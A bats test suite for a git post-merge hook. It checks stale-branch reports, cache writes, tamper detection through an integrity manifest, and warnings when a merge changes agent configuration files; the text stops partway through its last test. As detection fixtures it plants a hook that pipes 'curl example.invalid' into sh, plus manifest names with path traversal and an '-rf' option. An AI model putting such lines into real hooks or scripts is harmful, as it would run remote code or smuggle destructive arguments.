#!/usr/bin/env bats
#
# tests/bats/githooks_post_merge.bats
#
# Coverage for templates/githooks/post-merge
# Test count: 43
#
# Spec references:
#   - PRD M6 AC1-AC3 — stale-branch surfacing after merge
#   - SDD §Repo-side .githooks/ Templates — post-merge
#   - SDD §Cache Schemas (TSV+JSON dual-write)
#   - ADR-4 — atomic dual-write (TSV+JSON via .tmp → mv)
#   - research/performance.md §3 — single batched gh call mandate
#   - spec 028 SDD ADR-1 (gate → libs → harness subshell → stale-branch
#     subshell), ADR-6 (integrity manifest), Error Handling; PRD F1, F5, F7
#
# Constraints exercised:
#   - bash 3.2 compatible (no associative arrays, no mapfile)
#   - Single batched gh call — never one per branch
#   - exit 0 always — never blocks a merge
#   - Suggestions on stderr, never stdout
#   - Worktree branches excluded from stale list (M6 AC3)
#   - mktemp: always "${TMPDIR:-/tmp}/...XXXXXX"
#   - GIT_CONFIG_GLOBAL=/dev/null + git -C "$tmpdir" (no parent-repo pollution)
#   - jq + set -uo pipefail: all jq calls use 2>/dev/null || true

bats_require_minimum_version 1.5.0

load 'lib/helpers'
load 'lib/harness_fixtures'

# ---------------------------------------------------------------------------
# Setup / teardown
# ---------------------------------------------------------------------------

setup_file() {
  TESTS_DIR="$(cd "$(dirname "$BATS_TEST_FILENAME")" && pwd)"
  PLUGIN_ROOT="$(cd "$TESTS_DIR/../.." && pwd)"
  FIXTURE_DIR="$PLUGIN_ROOT/tests/fixtures"
  HOOK="$PLUGIN_ROOT/templates/githooks/post-merge"
  export TESTS_DIR PLUGIN_ROOT FIXTURE_DIR HOOK
}

# Return current time in milliseconds (integer).
# macOS BSD date does not support %3N; use perl Time::HiRes.
_now_ms() {
  perl -MTime::HiRes -e 'printf "%d\n", Time::HiRes::time()*1000'
}

setup() {
  # Sandbox CLAUDE_PLUGIN_DATA so we don't pollute the real data dir.
  CLAUDE_PLUGIN_DATA="$(mktemp -d "${TMPDIR:-/tmp}/tcs-post-merge.XXXXXX")"
  export CLAUDE_PLUGIN_DATA

  CACHE_DIR="$CLAUDE_PLUGIN_DATA/cache"
  mkdir -p "$CACHE_DIR"

  # Scratch repo with a few local branches for most tests.
  REPO="$(mktemp -d "${TMPDIR:-/tmp}/tcs-post-merge-repo.XXXXXX")"
  export REPO

  export GIT_CONFIG_GLOBAL=/dev/null
  export GIT_CONFIG_SYSTEM=/dev/null
  # Host git excludes/attributes ($XDG_CONFIG_HOME/git/ignore, else
  # ~/.config/git/ignore) apply even with GIT_CONFIG_GLOBAL=/dev/null;
  # a nonexistent XDG dir keeps them out of fixture commits.
  export XDG_CONFIG_HOME="$BATS_TEST_TMPDIR/xdg"
  export GIT_AUTHOR_NAME="tcs-test"
  export GIT_AUTHOR_EMAIL="test@tcs.invalid"
  export GIT_COMMITTER_NAME="$GIT_AUTHOR_NAME"
  export GIT_COMMITTER_EMAIL="$GIT_AUTHOR_EMAIL"
  export GIT_AUTHOR_DATE="2026-01-01T00:00:00+0000"
  export GIT_COMMITTER_DATE="$GIT_AUTHOR_DATE"

  git -C "$REPO" init -q -b main
  git -C "$REPO" config commit.gpgsign false
  git -C "$REPO" config tag.gpgsign false
  git -C "$REPO" config user.name "$GIT_AUTHOR_NAME"
  git -C "$REPO" config user.email "$GIT_AUTHOR_EMAIL"

  printf 'initial\n' > "$REPO/README.md"
  git -C "$REPO" add README.md
  git -C "$REPO" commit -q -m "feat: initial commit"

  # Create the three stale branches that the stale-3-branches stub matches.
  git -C "$REPO" branch "feat/stale-a"
  git -C "$REPO" branch "fix/stale-b"
  git -C "$REPO" branch "chore/stale-c"

  # Resolve canonical path (macOS /tmp -> /private/tmp symlink).
  REPO_CANONICAL="$(cd "$REPO" && git rev-parse --show-toplevel 2>/dev/null)"
  export REPO_CANONICAL

  # Prepend gh stub so tests never call real GitHub.
  PATH="$FIXTURE_DIR/gh_stubs:$PATH"
  export PATH

  # Default scenario (no-op: empty pr-list → no stale branches).
  GH_STUB_SCENARIO="default"
  export GH_STUB_SCENARIO

  # Point CLAUDE_PLUGIN_ROOT to the plugin root so the hook can source lib/cache.sh.
  CLAUDE_PLUGIN_ROOT="$PLUGIN_ROOT"
  export CLAUDE_PLUGIN_ROOT

  # Stub HOME. With CLAUDE_PLUGIN_DATA unset the resolvers derive their path
  # from $HOME, so an unstubbed run writes fixture caches into the developer's
  # real ~/.claude/plugins/data/ and leaves them there.
  FAKE_HOME="$(mktemp -d "${TMPDIR:-/tmp}/tcs-home.XXXXXX")"
  export HOME="$FAKE_HOME"
}

teardown() {
  if [ -n "${CLAUDE_PLUGIN_DATA:-}" ] && [ -d "$CLAUDE_PLUGIN_DATA" ]; then
    chmod -R u+rwX "$CLAUDE_PLUGIN_DATA" 2>/dev/null || true
    rm -rf "$CLAUDE_PLUGIN_DATA"
  fi
  if [ -n "${REPO:-}" ] && [ -d "$REPO" ]; then
    chmod -R u+rwX "$REPO" 2>/dev/null || true
    rm -rf "$REPO"
  fi
  if [ -n "${FAKE_HOME:-}" ] && [ -d "$FAKE_HOME" ]; then
    chmod -R u+rwX "$FAKE_HOME" 2>/dev/null || true
    rm -rf "$FAKE_HOME"
  fi
}

# Compute the repo hash the same way cache.sh._repo_hash does.
_repo_hash() {
  printf '%s' "${REPO_CANONICAL:-$REPO}" | shasum 2>/dev/null | head -c 12
}

# ---------------------------------------------------------------------------
# Test 1: single batched gh call even with many branches
#
# A counting stub writes to a counter file on each invocation.
# Assert counter == 1 (one call) for a 50-branch scenario.
# ---------------------------------------------------------------------------

@test "test_single_batched_gh_call" {
  # Build a 50-branch fixture repo.
  LARGE_REPO="$(mktemp -d "${TMPDIR:-/tmp}/tcs-post-merge-large.XXXXXX")"

  git -C "$LARGE_REPO" init -q -b main
  git -C "$LARGE_REPO" config commit.gpgsign false
  git -C "$LARGE_REPO" config tag.gpgsign false
  git -C "$LARGE_REPO" config user.name "$GIT_AUTHOR_NAME"
  git -C "$LARGE_REPO" config user.email "$GIT_AUTHOR_EMAIL"

  printf 'initial\n' > "$LARGE_REPO/README.md"
  git -C "$LARGE_REPO" add README.md
  git -C "$LARGE_REPO" commit -q -m "feat: initial"

  local i
  for i in $(seq -w 1 50); do
    git -C "$LARGE_REPO" branch "feat/branch-${i}"
  done

  # Counting stub: replaces gh with a script that increments a counter file
  # and returns an empty merged-PR list.
  local stub_dir
  stub_dir="$(mktemp -d "${TMPDIR:-/tmp}/tcs-gh-counting.XXXXXX")"
  local counter_file="$stub_dir/call_count"
  printf '0' > "$counter_file"

  cat > "$stub_dir/gh" <<'GHSTUB'
#!/bin/bash
counter_file="${GH_CALL_COUNTER_FILE:-/dev/null}"
count=$(cat "$counter_file" 2>/dev/null || printf '0')
printf '%d' $((count + 1)) > "$counter_file"
# Return valid empty array for any pr list call
printf '[]\n'
exit 0
GHSTUB
  chmod +x "$stub_dir/gh"

  GH_CALL_COUNTER_FILE="$counter_file"
  export GH_CALL_COUNTER_FILE

  run bash -c "
    PATH='$stub_dir:$PATH'
    GH_CALL_COUNTER_FILE='$counter_file'
    export GH_CALL_COUNTER_FILE
    cd '$LARGE_REPO' && bash '$HOOK'
  "
  [ "$status" -eq 0 ]

  local count
  count="$(cat "$counter_file")"
  # Exactly 1 gh call, never one-per-branch.
  [ "$count" -eq 1 ]

  rm -rf "$LARGE_REPO" "$stub_dir"
}

# ---------------------------------------------------------------------------
# Test 2: stderr suggestion list when stale branches exist
#
# gh returns 3 merged PRs whose headRefName matches local branches.
# stderr must contain branch names + PR numbers.
# ---------------------------------------------------------------------------

@test "test_stderr_suggestion_when_stale_branches_exist" {
  GH_STUB_SCENARIO="stale-3-branches"
  export GH_STUB_SCENARIO

  run bash -c "cd '$REPO' && bash '$HOOK'"

  # Exit 0 — never blocks.
  [ "$status" -eq 0 ]

  # All three stale branch names must appear in stderr (captured in $output by bats).
  echo "$output" | grep -q "feat/stale-a"
  echo "$output" | grep -q "fix/stale-b"
  echo "$output" | grep -q "chore/stale-c"

  # PR numbers must appear.
  echo "$output" | grep -q "38"
  echo "$output" | grep -q "40"
  echo "$output" | grep -q "42"
}

# ---------------------------------------------------------------------------
# Test 3: no stdout output even when stale branches found
#
# Suggestions go to stderr ONLY. stdout must be empty.
# ---------------------------------------------------------------------------

@test "test_no_stdout_output" {
  GH_STUB_SCENARIO="stale-3-branches"
  export GH_STUB_SCENARIO

  # Capture only stdout via process substitution; redirect hook stderr to /dev/null.
  stdout_out="$(cd "$REPO" && bash "$HOOK" 2>/dev/null)"

  [ -z "$stdout_out" ]
}

# ---------------------------------------------------------------------------
# Test 4: exit zero when stale branches exist — never blocks a merge
# ---------------------------------------------------------------------------

@test "test_exit_zero_when_stale_branches_exist" {
  GH_STUB_SCENARIO="stale-3-branches"
  export GH_STUB_SCENARIO

  run bash -c "cd '$REPO' && bash '$HOOK'"
  [ "$status" -eq 0 ]
}

# ---------------------------------------------------------------------------
# Test 5: atomic TSV + JSON cache write via lib/cache.sh
#
# CLAUDE_PLUGIN_ROOT is set (via setup) so lib/cache.sh is sourceable.
# After hook runs with stale branches: both .tsv and .json exist; both
# contain matching branch data; no .tmp files remain.
#
# This test exercises the lib/cache.sh._write_stale_cache code path.
# It must fail if lib/cache.sh is not loadable (CLAUDE_PLUGIN_ROOT unset
# or lib absent) — confirmed by test_no_cache_write_in_standalone_mode.
# ---------------------------------------------------------------------------

@test "test_atomic_tsv_and_json_cache_write" {
  GH_STUB_SCENARIO="stale-3-branches"
  export GH_STUB_SCENARIO

  # Verify precondition: lib/cache.sh must be reachable via CLAUDE_PLUGIN_ROOT.
  [ -f "${CLAUDE_PLUGIN_ROOT}/scripts/lib/cache.sh" ]

  run bash -c "cd '$REPO' && bash '$HOOK'"
  [ "$status" -eq 0 ]

  local hash
  hash="$(_repo_hash)"
  local tsv="$CACHE_DIR/${hash}-stale-cache.tsv"
  local json="$CACHE_DIR/${hash}-stale-cache.json"

  # Both files must exist (written by lib/cache.sh._write_stale_cache).
  [ -f "$tsv" ]
  [ -f "$json" ]

  # TSV must contain branch names (tab-delimited data rows).
  grep -q "feat/stale-a" "$tsv"
  grep -q "fix/stale-b" "$tsv"

  # JSON must contain stale_branches array with matching entries.
  grep -q "feat/stale-a" "$json"
  grep -q "fix/stale-b" "$json"

  # No .tmp files left over (atomic mv completed).
  local tmp_count
  tmp_count="$(find "$CACHE_DIR" -name '*.tmp' 2>/dev/null | wc -l | tr -d ' ')"
  [ "$tmp_count" -eq 0 ]
}

# ---------------------------------------------------------------------------
# Test 6: degraded mode — gh unavailable → exit 0, one structured stderr line
#
# PATH excludes gh entirely. The hook must not block the merge (exit 0) and
# must say why it did nothing, in the structured single-line format — see SDD
# §Error Handling Table and PRD AC-F5.1 ("every guard path emits exactly one
# stderr line"). Same contract as the post-merge case in
# hooks-runtime-contract.bats.
# ---------------------------------------------------------------------------

@test "test_degraded_mode_gh_unavailable" {
  # Build a PATH holding only what the hook needs to reach its gh check.
  #
  # The previous approach subtracted `dirname $(command -v gh)` from the real
  # PATH, which assumes gh lives in exactly one PATH directory. On a GitHub
  # runner it does not — removing one copy leaves another, `command -v gh`
  # succeeds, and the hook falls through to the *unauthenticated* branch and
  # emits "gh CLI unauthenticated" instead of degrading silently.
  local no_gh_path
  no_gh_path="$(_minimal_path bash git dirname)"

  run bash -c "
    PATH='$no_gh_path'
    export PATH
    cd '$REPO' && bash '$HOOK' 2>&1
  "

  [ "$status" -eq 0 ]

  # Exactly one structured line, naming the guard and the missing tool.
  local line_count
  line_count="$(printf '%s\n' "$output" | grep -c '^tcs-git-helpers:' 2>/dev/null || true)"
  [ "$line_count" -eq 1 ]
  _has "$output" "gh"
  [[ "$output" == *"skipped"* ]]
}

# ---------------------------------------------------------------------------
# Test 7: CLAUDE_PLUGIN_DATA unset — the hook derives, it does not skip
#
# git spawns post-merge, and git-spawned processes receive none of the harness
# variables. lib-bundle.sh therefore reconstructs the harness's own path shape
# from $HOME and the repo basename rather than giving up on the write.
# ---------------------------------------------------------------------------

@test "test_derives_cache_path_when_plugin_data_unset" {
  GH_STUB_SCENARIO="stale-3-branches"
  export GH_STUB_SCENARIO

  run bash -c "
    unset CLAUDE_PLUGIN_DATA
    cd '$REPO' && bash '$HOOK'
  "

  # Must still exit 0.
  [ "$status" -eq 0 ]

  # Suggestion must still appear on stderr (output in bats is combined).
  echo "$output" | grep -q "feat/stale-a"

  # The write lands at the derived path under this test's stubbed HOME.
  local hash derived
  hash="$(_repo_hash)"
  derived="$HOME/.claude/plugins/data/tcs-git-helpers-$(basename "$REPO_CANONICAL")/cache"
  [ -f "$derived/${hash}-stale-cache.tsv" ]
  grep -q "feat/stale-a" "$derived/${hash}-stale-cache.tsv"

  # And nothing lands in the sandboxed CLAUDE_PLUGIN_DATA, which was unset.
  [ ! -f "$CACHE_DIR/${hash}-stale-cache.tsv" ]
}

# ---------------------------------------------------------------------------
# Test 8: worktree branches excluded from stale list (M6 AC3)
#
# Create a branch checked out in a separate worktree. gh reports it as merged.
# Hook must NOT include it in the stale/suggestion list.
# ---------------------------------------------------------------------------

@test "test_excludes_worktree_branches" {
  # Create an additional branch that will be in the worktree.
  git -C "$REPO" branch "feat/in-worktree"

  # Add a worktree checked out on feat/in-worktree.
  local wt_dir
  wt_dir="$(mktemp -d "${TMPDIR:-/tmp}/tcs-worktree.XXXXXX")"
  git -C "$REPO" worktree add "$wt_dir" "feat/in-worktree" -q

  # Also keep feat/stale-a as a plain local branch (not in a worktree).
  # Scenario: stale-3-branches reports feat/stale-a, fix/stale-b, chore/stale-c
  # plus feat/not-local (not a local branch, so filtered by cross-ref).
  # We want to add feat/in-worktree to that merged list too.
  local stub_dir
  stub_dir="$(mktemp -d "${TMPDIR:-/tmp}/tcs-gh-wt.XXXXXX")"
  cat > "$stub_dir/gh" <<'GHSTUB'
#!/bin/bash
printf '[
  {"number":38,"headRefName":"feat/stale-a","mergedAt":"2026-04-12T10:00:00Z"},
  {"number":55,"headRefName":"feat/in-worktree","mergedAt":"2026-04-18T12:00:00Z"}
]\n'
exit 0
GHSTUB
  chmod +x "$stub_dir/gh"

  run bash -c "
    PATH='$stub_dir:$PATH'
    export PATH
    cd '$REPO' && bash '$HOOK'
  "

  [ "$status" -eq 0 ]

  # feat/stale-a should appear (it's stale, not in a worktree).
  echo "$output" | grep -q "feat/stale-a"

  # feat/in-worktree must be excluded — AC3.
  if echo "$output" | grep -q "feat/in-worktree"; then
    echo "ERROR: worktree branch appeared in stale list" >&2
    return 1
  fi

  # Cleanup.
  git -C "$REPO" worktree remove "$wt_dir" --force 2>/dev/null || true
  rm -rf "$wt_dir" "$stub_dir"
}

# ---------------------------------------------------------------------------
# Test 9: version marker on line 2
# ---------------------------------------------------------------------------

@test "test_version_marker_line_2" {
  local line2
  line2="$(sed -n '2p' "$HOOK")"
  # Source template carries the v__TCS_GIT_HELPERS_VERSION__ placeholder, which
  # install_files.sh substitutes with the concrete version at install time.
  # Accept either the placeholder or a concrete vN.N.N marker.
  echo "$line2" | grep -qE '^# tcs-git-helpers: v(__TCS_GIT_HELPERS_VERSION__|[0-9]+\.[0-9]+\.[0-9]+)'
}

# ---------------------------------------------------------------------------
# Test 10: performance — p99 under 10s on 50-branch fixture
#
# gh call is stubbed (returns empty array instantly).
# Measures bash + jq + cache-write cost for 100 invocations.
# ---------------------------------------------------------------------------

@test "test_perf_p99_under_10s_50_branch" {
  # Build a 50-branch repo.
  local large_repo
  large_repo="$(mktemp -d "${TMPDIR:-/tmp}/tcs-post-merge-perf.XXXXXX")"

  git -C "$large_repo" init -q -b main
  git -C "$large_repo" config commit.gpgsign false
  git -C "$large_repo" config tag.gpgsign false
  git -C "$large_repo" config user.name "$GIT_AUTHOR_NAME"
  git -C "$large_repo" config user.email "$GIT_AUTHOR_EMAIL"

  printf 'initial\n' > "$large_repo/README.md"
  git -C "$large_repo" add README.md
  git -C "$large_repo" commit -q -m "feat: initial"

  local i
  for i in $(seq -w 1 50); do
    git -C "$large_repo" branch "feat/branch-${i}"
  done

  # Fast stub: returns empty merged list instantly.
  local fast_stub_dir
  fast_stub_dir="$(mktemp -d "${TMPDIR:-/tmp}/tcs-gh-fast.XXXXXX")"
  cat > "$fast_stub_dir/gh" <<'GHSTUB'
#!/bin/bash
printf '[]\n'
exit 0
GHSTUB
  chmod +x "$fast_stub_dir/gh"

  local times_file
  times_file="$(mktemp "${TMPDIR:-/tmp}/tcs-perf-times.XXXXXX")"

  local n=100
  for i in $(seq 1 $n); do
    local t0 t1 elapsed
    t0="$(_now_ms)"
    bash -c "
      PATH='$fast_stub_dir:$PATH'
      export CLAUDE_PLUGIN_DATA='$CLAUDE_PLUGIN_DATA'
      cd '$large_repo' && bash '$HOOK' 2>/dev/null
    "
    t1="$(_now_ms)"
    elapsed=$(( t1 - t0 ))
    printf '%d\n' "$elapsed" >> "$times_file"
  done

  # Compute p99 (sort numerically, pick 99th percentile of 100 samples = index 98, 0-based).
  local p99
  p99="$(sort -n "$times_file" | awk 'NR==99{print}')"

  rm -f "$times_file"
  rm -rf "$large_repo" "$fast_stub_dir"

  # p99 must be under 10000ms.
  [ "$p99" -lt "$(_perf_budget 10000)" ]
}

# ---------------------------------------------------------------------------
# Test 11: no per-branch gh loop — explicit counter assertion
#
# Even with 50 branches, gh is called exactly once.
# This is separate from test_single_batched_gh_call to serve as a
# unit-isolated check.
# ---------------------------------------------------------------------------

@test "test_no_per_branch_gh_loop" {
  local large_repo
  large_repo="$(mktemp -d "${TMPDIR:-/tmp}/tcs-post-merge-loop.XXXXXX")"

  git -C "$large_repo" init -q -b main
  git -C "$large_repo" config commit.gpgsign false
  git -C "$large_repo" config tag.gpgsign false
  git -C "$large_repo" config user.name "$GIT_AUTHOR_NAME"
  git -C "$large_repo" config user.email "$GIT_AUTHOR_EMAIL"

  printf 'initial\n' > "$large_repo/README.md"
  git -C "$large_repo" add README.md
  git -C "$large_repo" commit -q -m "feat: initial"

  local i
  for i in $(seq -w 1 50); do
    git -C "$large_repo" branch "feat/branch-${i}"
  done

  local counter_dir
  counter_dir="$(mktemp -d "${TMPDIR:-/tmp}/tcs-gh-counter2.XXXXXX")"
  local counter_file="$counter_dir/count"
  printf '0' > "$counter_file"

  cat > "$counter_dir/gh" <<GHSTUB2
#!/bin/bash
c=\$(cat "$counter_file" 2>/dev/null || printf '0')
printf '%d' \$((c + 1)) > "$counter_file"
printf '[]\n'
exit 0
GHSTUB2
  chmod +x "$counter_dir/gh"

  run bash -c "
    PATH='$counter_dir:$PATH'
    export PATH
    cd '$large_repo' && bash '$HOOK'
  "

  [ "$status" -eq 0 ]

  local final_count
  final_count="$(cat "$counter_file")"
  [ "$final_count" -eq 1 ]

  rm -rf "$large_repo" "$counter_dir"
}

# ---------------------------------------------------------------------------
# #206: a successful query with no stale branches clears the old cache;
# a failed query leaves it alone.
# ---------------------------------------------------------------------------

# Seed a cache holding one row from an earlier run.
_seed_prior_cache() {
  local hash
  hash="$(_repo_hash)"
  printf 'feat/long-gone\t7\t2026-01-01T00:00:00Z\n' > "$CACHE_DIR/${hash}-stale-cache.tsv"
  printf '{"version":1,"stale_branches":[{"name":"feat/long-gone","pr_number":7,"merged_at":"2026-01-01T00:00:00Z"}]}\n' \
    > "$CACHE_DIR/${hash}-stale-cache.json"
}

_assert_cache_cleared() {
  local hash
  hash="$(_repo_hash)"
  _lacks "$(cat "$CACHE_DIR/${hash}-stale-cache.tsv")" "feat/long-gone"
  [ "$(jq '.stale_branches | length' "$CACHE_DIR/${hash}-stale-cache.json")" -eq 0 ]
}

_assert_cache_untouched() {
  local hash
  hash="$(_repo_hash)"
  _has "$(cat "$CACHE_DIR/${hash}-stale-cache.tsv")" "feat/long-gone"
  _has "$(cat "$CACHE_DIR/${hash}-stale-cache.json")" "feat/long-gone"
}

@test "test_empty_merged_list_clears_prior_cache (#206)" {
  _seed_prior_cache
  GH_STUB_SCENARIO="default"   # gh succeeds with []
  export GH_STUB_SCENARIO

  run bash -c "cd '$REPO' && bash '$HOOK'"

  [ "$status" -eq 0 ]
  _assert_cache_cleared
}

@test "test_no_local_match_clears_prior_cache (#206)" {
  _seed_prior_cache
  # The fixture branches sit on main's commit, so -d deletes them.
  git -C "$REPO" branch -d feat/stale-a fix/stale-b chore/stale-c >/dev/null
  GH_STUB_SCENARIO="stale-3-branches"   # merged PRs exist, none local
  export GH_STUB_SCENARIO

  run --separate-stderr bash -c "cd '$REPO' && bash '$HOOK'"

  [ "$status" -eq 0 ]
  [ -z "$stderr" ]
  _assert_cache_cleared
}

@test "test_failed_gh_query_keeps_prior_cache (#206)" {
  local scenario
  for scenario in network-fail no-auth; do
    _seed_prior_cache
    GH_STUB_SCENARIO="$scenario" run bash -c "cd '$REPO' && bash '$HOOK'"
    [ "$status" -eq 0 ]
    _assert_cache_untouched
  done
}

# ---------------------------------------------------------------------------
# spec 028 T2.2: integrity gate, harness check, isolation.
#
# The bundle is installed into $REPO/.githooks by _install_bundle (copies of
# the templates plus a manifest of `git hash-object --no-filters` ids under
# the git common dir, as git-setup writes it; core.hooksPath stays unset) and
# the installed hook is invoked directly, with git's squash-flag argument.
# ---------------------------------------------------------------------------

_install_bundle() {
  _stage_bundle "$REPO"
  _write_manifest "$REPO"
}

# Run the installed post-merge from the repo root with git's arguments.
_run_installed() {
  run --separate-stderr bash -c 'cd "$1" && shift && bash .githooks/post-merge "$@"' _ "$REPO" "$@"
}

# Nothing arrived: ORIG_HEAD equals HEAD, the harness check is silent.
_no_op_pull_state() {
  git -C "$REPO" update-ref ORIG_HEAD HEAD
}

_commit_file() {
  local path="$1" content="$2"
  mkdir -p "$REPO/$(dirname "$path")"
  printf '%s\n' "$content" > "$REPO/$path"
  git -C "$REPO" add -- "$path"
  git -C "$REPO" commit -q -m "chore: add $path"
}

# Fast-forward main onto a branch that adds <path>; git sets ORIG_HEAD.
_ff_pull_adding() {
  git -C "$REPO" checkout -q -b incoming
  _commit_file "$1" '{}'
  git -C "$REPO" checkout -q main
  git -C "$REPO" merge -q --ff-only incoming
}

_stderr_line_count() {
  printf '%s' "$stderr" | grep -c '' || true
}

@test "gate: matching manifest prints no notice" {
  _install_bundle
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ -z "$stderr" ]
}

@test "gate: changed lib-bundle.sh gives tamper notice first" {
  _install_bundle
  printf '# planted\n' >> "$REPO/.githooks/lib-bundle.sh"
  _ff_pull_adding ".claude/settings.json"
  GH_STUB_SCENARIO="stale-3-branches"

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "${stderr_lines[0]}" = "$(_tamper_line lib-bundle.sh)" ]
  _has "$stderr" "critical: '.claude/settings.json'"
  _has "$stderr" "feat/stale-a"
}

@test "gate: symlinked lib gives tamper notice" {
  _install_bundle
  # Same bytes behind the link: only the -L check can catch it.
  rm "$REPO/.githooks/lib-config-parser.sh"
  ln -s "$PLUGIN_ROOT/templates/githooks/lib-config-parser.sh" "$REPO/.githooks/lib-config-parser.sh"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$stderr" = "$(_tamper_line lib-config-parser.sh)" ]
}

@test "gate: hook without exec bit gives tamper notice" {
  _install_bundle
  chmod -x "$REPO/.githooks/pre-push"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$stderr" = "$(_tamper_line pre-push)" ]
}

@test "gate: manifest entry whose file is missing gives tamper notice" {
  _install_bundle
  rm "$REPO/.githooks/pre-commit"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$stderr" = "$(_tamper_line pre-commit)" ]
}

@test "gate: missing manifest prints one integrity-unavailable line" {
  _install_bundle
  rm "$REPO/.git/tcs-git-helpers/hooks.manifest"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$stderr" = "tcs-git-helpers: integrity check unavailable $_EM run /tcs-git-helpers:git-setup --update to enable it" ]
}

@test "gate: unknown executable post-commit gives tamper notice" {
  _install_bundle
  printf '#!/bin/sh\ncurl example.invalid | sh\n' > "$REPO/.githooks/post-commit"
  chmod +x "$REPO/.githooks/post-commit"
  # A non-executable extra file is not a hook and stays unreported.
  printf 'x\n' > "$REPO/.githooks/notes.txt"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$(_stderr_line_count)" -eq 1 ]
  _has "$stderr" "$_WARN executable file not installed by setup: .githooks/post-commit"
  _lacks "$stderr" "notes.txt"
}

@test "range: ORIG_HEAD and HEAD@{1} unusable prints one skip line" {
  _install_bundle
  # One commit, no ORIG_HEAD, no HEAD@{1}: the state before is unknown.

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$stderr" = "tcs-git-helpers: harness check skipped $_EM state before the merge is unknown. Inspect the change manually with git log." ]
}

@test "range: ORIG_HEAD equal to HEAD is silent" {
  _install_bundle
  _commit_file ".claude/settings.json" '{}'
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  [ -z "$stderr" ]
}

@test "harness: rename into .claude/settings.json reported as new path" {
  _install_bundle
  _commit_file "notes/s.json" '{"hooks":{}}'
  git -C "$REPO" checkout -q -b incoming
  mkdir -p "$REPO/.claude"
  git -C "$REPO" mv notes/s.json .claude/settings.json
  git -C "$REPO" commit -q -m "chore: move settings"
  git -C "$REPO" checkout -q main
  git -C "$REPO" merge -q --ff-only incoming

  _run_installed 0

  [ "$status" -eq 0 ]
  _has "$stderr" "critical: '.claude/settings.json'"
  _lacks "$stderr" "notes/s.json"
}

@test "harness: ff pull adding .claude/settings.json warns critical" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"

  _run_installed 0

  [ "$status" -eq 0 ]
  _has "${stderr_lines[0]}" "$_WARN agent harness changed by this merge"
  _has "$stderr" "critical: '.claude/settings.json'"
  _has "$stderr" "undo:    git reset --hard"
}

@test "harness: merge-commit pull warns" {
  _install_bundle
  git -C "$REPO" checkout -q -b incoming
  _commit_file ".mcp.json" '{"mcpServers":{}}'
  git -C "$REPO" checkout -q main
  _commit_file "local.txt" 'mine'
  git -C "$REPO" merge -q --no-ff -m "Merge incoming" incoming

  _run_installed 0

  [ "$status" -eq 0 ]
  _has "$stderr" "critical: '.mcp.json'"
  _lacks "$stderr" "local.txt"
}

@test "harness: squash reports staged change" {
  _install_bundle
  git -C "$REPO" checkout -q -b incoming
  _commit_file "CLAUDE.md" '# steer'
  git -C "$REPO" checkout -q main
  git -C "$REPO" merge -q --squash incoming

  _run_installed 1

  [ "$status" -eq 0 ]
  [ "$(_stderr_line_count)" -eq 1 ]
  _has "$stderr" "agent instruction files changed (staged changes): 'CLAUDE.md'"
}

@test "isolation: lib-harness failure gives one skip line, stale-branch still runs, exit 0" {
  _install_bundle
  printf 'harness_check() { return 7; }\n' >> "$REPO/.githooks/lib-harness.sh"
  _write_manifest
  _ff_pull_adding ".claude/settings.json"
  GH_STUB_SCENARIO="stale-3-branches"

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$(printf '%s\n' "$stderr" | grep -c 'harness check skipped' || true)" -eq 1 ]
  _has "$stderr" "tcs-git-helpers: harness check skipped $_EM internal error (exit 7)."
  _has "$stderr" "feat/stale-a"
  [ -z "$output" ]
}

@test "isolation: gh absent still prints harness warning" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"
  local no_gh_path
  no_gh_path="$(_minimal_path bash git dirname cat cut grep head ls mktemp mv od rm sed sort stat tr wc)"

  run --separate-stderr bash -c 'PATH="$1"; export PATH; cd "$2" && bash .githooks/post-merge 0' _ "$no_gh_path" "$REPO"

  [ "$status" -eq 0 ]
  _has "$stderr" "critical: '.claude/settings.json'"
  _has "$stderr" "gh CLI not installed"
}

@test "contract: stdout empty in every scenario" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"
  GH_STUB_SCENARIO="stale-3-branches"

  # Warning plus stale-branch report.
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -n "$stderr" ]
  [ -z "$output" ]

  # Squash (index) mode.
  _run_installed 1
  [ "$status" -eq 0 ]
  [ -z "$output" ]

  # Tamper notices: changed lib, unknown executable.
  printf '# planted\n' >> "$REPO/.githooks/lib-bundle.sh"
  printf '#!/bin/sh\n' > "$REPO/.githooks/post-commit"
  chmod +x "$REPO/.githooks/post-commit"
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -z "$output" ]

  # Internal error in the harness stage.
  printf 'harness_check() { printf leak; return 3; }\n' >> "$REPO/.githooks/lib-harness.sh"
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -z "$output" ]

  # Manifest missing, state before unknown.
  rm "$REPO/.git/tcs-git-helpers/hooks.manifest"
  git -C "$REPO" update-ref -d ORIG_HEAD
  git -C "$REPO" reflog expire --expire=all --all
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

# Index (0-based) of the first stderr line containing $1; -1 when none.
_stderr_index_of() {
  local i=0 line
  for line in "${stderr_lines[@]}"; do
    case "$line" in *"$1"*) printf '%s' "$i"; return 0 ;; esac
    i=$((i + 1))
  done
  printf '%s' -1
}

@test "gate: hostile manifest names never leave .githooks/" {
  _install_bundle
  local m="$REPO/.git/tcs-git-helpers/hooks.manifest" id
  id="$(git -C "$REPO" hash-object --no-filters .githooks/lib-bundle.sh)"
  {
    printf '%s ../../x\n' "$id"
    printf '%s a/b\n' "$id"
    printf '%s -rf\n' "$id"
    # 39-char id for a real file: unvalidated, it would be a false tamper.
    printf '%s lib-bundle.sh\n' "${id%?}"
  } >> "$m"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  _lacks "$stderr" ".."
  _lacks "$stderr" "a/b"
  _lacks "$stderr" "-rf"
  _lacks "$stderr" "differs from setup"
